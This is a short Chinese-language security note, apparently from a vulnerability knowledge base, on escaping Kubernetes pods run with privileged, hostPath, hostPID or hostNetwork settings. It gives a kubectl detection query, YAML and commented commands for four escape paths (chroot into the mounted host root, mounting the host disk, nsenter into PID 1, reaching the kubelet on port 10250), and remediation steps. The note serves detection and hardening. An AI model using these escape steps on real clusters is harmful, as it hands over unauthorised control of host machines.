---
title: [K8s] privileged / hostPath / hostPID 逃逸
cve: -
severity: critical
cvss: 9.9
product: Kubernetes（Pod 安全策略缺失时）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
`privileged: true`、`hostPath: /`、`hostPID: true`、`hostNetwork: true` 任一项都能直接拿宿主机。

## 检测
```bash
# 找高危 pod
kubectl get pods -A -o json | jq '.items[] | select(
  .spec.hostPID == true or
  .spec.hostNetwork == true or
  (.spec.volumes[]?.hostPath.path == "/") or
  (.spec.containers[]?.securityContext.privileged == true)
) | {ns:.metadata.namespace, name:.metadata.name}'
```

## 四条逃逸路
```yaml
# 1 hostPath 根目录
volumes:
- name: host
  hostPath: { path: / }
# 容器内 chroot /host

# 2 privileged
securityContext:
  privileged: true
# 容器内 mount /dev/sda1 /mnt

# 3 hostPID
hostPID: true
# nsenter -t 1 -m -u -i -n -p -- sh

# 4 hostNetwork + 未授权 kubelet
hostNetwork: true
# 直接访问 node 的 10250
```

## 修复
```
启用 Pod Security Standards（restricted）
OPA / Kyverno 拦截 privileged / hostPath
RBAC 限制 pod 创建权限
```
